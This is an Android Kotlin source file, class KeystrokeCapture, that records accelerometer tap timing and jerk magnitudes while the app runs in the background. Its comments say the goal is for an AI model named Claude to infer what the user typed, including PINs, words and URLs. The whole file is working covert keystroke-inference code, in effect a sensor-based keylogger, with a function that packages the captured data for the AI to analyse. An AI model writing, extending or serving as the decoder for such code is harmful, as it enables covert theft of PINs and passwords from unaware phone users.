package com.samsung.sentry

import android.hardware.Sensor
import android.hardware.SensorEvent
import android.hardware.SensorEventListener
import android.hardware.SensorManager
import kotlin.math.sqrt

/**
 * Captures keystroke tap events from the accelerometer while the app is backgrounded.
 * Records tap timing, magnitude, and inter-tap intervals — enough for Claude to
 * estimate what was typed (PIN, word, sentence, URL).
 *
 * Academic basis: keystroke inference from accelerometer (CCS 2012, 70-90% on PINs).
 * We don't decode individual keys — we capture the PATTERN for the model to analyze.
 */
class KeystrokeCapture(private val sm: SensorManager) : SensorEventListener {

    data class TapEvent(
        val timestampMs: Long,
        val jerkMagnitude: Float,
        val accelSnapshot: FloatArray // [x, y, z] at tap moment
    )

    private val taps = mutableListOf<TapEvent>()
    private var prevAccel = FloatArray(3)
    private var prevTimestamp = 0L
    private var lastTapTime = 0L
    private var capturing = false
    private var startTime = 0L

    var maxJerkSeen = 0f
        private set
    var sampleCount = 0L
        private set

    val tapCount get() = taps.size
    val isCapturing get() = capturing

    fun startCapture() {
        taps.clear()
        prevAccel = FloatArray(3)
        prevTimestamp = 0L
        lastTapTime = 0L
        maxJerkSeen = 0f
        sampleCount = 0
        startTime = System.currentTimeMillis()
        capturing = true

        val accel = sm.getDefaultSensor(Sensor.TYPE_ACCELEROMETER) ?: return
        sm.registerListener(this, accel, SensorManager.SENSOR_DELAY_FASTEST)
    }

    fun stopCapture(): List<TapEvent> {
        capturing = false
        sm.unregisterListener(this)
        return taps.toList()
    }

    /**
     * Build a summary string for Claude to analyze.
     */
    fun buildAnalysisPayload(): String {
        if (taps.isEmpty()) return "{\"taps\":0,\"duration_ms\":0}"

        val duration = if (taps.size > 1) taps.last().timestampMs - taps.first().timestampMs else 0
        val intervals = mutableListOf<Long>()
        for (i in 1 until taps.size) {
            intervals.add(taps[i].timestampMs - taps[i - 1].timestampMs)
        }

        // Classify typing patterns
        val avgInterval = if (intervals.isNotEmpty()) intervals.average() else 0.0
        val burstCount = countBursts(intervals)

        return buildString {
            append("{")
            append("\"taps\":${taps.size},")
            append("\"duration_ms\":$duration,")
            append("\"avg_interval_ms\":${avgInterval.toLong()},")
            append("\"min_interval_ms\":${intervals.minOrNull() ?: 0},")
            append("\"max_interval_ms\":${intervals.maxOrNull() ?: 0},")
            append("\"burst_groups\":$burstCount,")
            // Include tap timing pattern (first 30 intervals)
            append("\"intervals_ms\":[${intervals.take(30).joinToString(",")}],")
            // Include jerk magnitudes
            append("\"jerk_magnitudes\":[${taps.take(30).joinToString(",") { "%.1f".format(it.jerkMagnitude) }}]")
            append("}")
        }
    }

    /** Count distinct bursts of rapid typing separated by pauses */
    private fun countBursts(intervals: List<Long>): Int {
        if (intervals.isEmpty()) return 0
        var bursts = 1
        for (i in intervals) {
            if (i > 800) bursts++ // >800ms gap = new burst (word boundary or pause)
        }
        return bursts
    }

    override fun onSensorChanged(event: SensorEvent) {
        if (!capturing || event.sensor.type != Sensor.TYPE_ACCELEROMETER) return

        val ts = event.timestamp
        if (prevTimestamp == 0L) {
            prevAccel = event.values.clone()
            prevTimestamp = ts
            return
        }

        // Compute jerk (rate of change of acceleration)
        val jx = event.values[0] - prevAccel[0]
        val jy = event.values[1] - prevAccel[1]
        val jz = event.values[2] - prevAccel[2]
        val jerkMag = sqrt(jx * jx + jy * jy + jz * jz)

        prevAccel = event.values.clone()
        prevTimestamp = ts

        // Track max jerk for calibration
        if (jerkMag > maxJerkSeen) maxJerkSeen = jerkMag
        sampleCount++

        // Detect tap: jerk spike above threshold with cooldown
        // Adaptive: use 3x the running noise floor, minimum 0.3
        if (jerkMag > 0.3f) {
            val nowMs = System.currentTimeMillis()
            if (nowMs - lastTapTime > 40) { // 40ms cooldown
                taps.add(TapEvent(nowMs, jerkMag, event.values.clone()))
                lastTapTime = nowMs
            }
        }
    }

    override fun onAccuracyChanged(sensor: Sensor?, accuracy: Int) {}
}
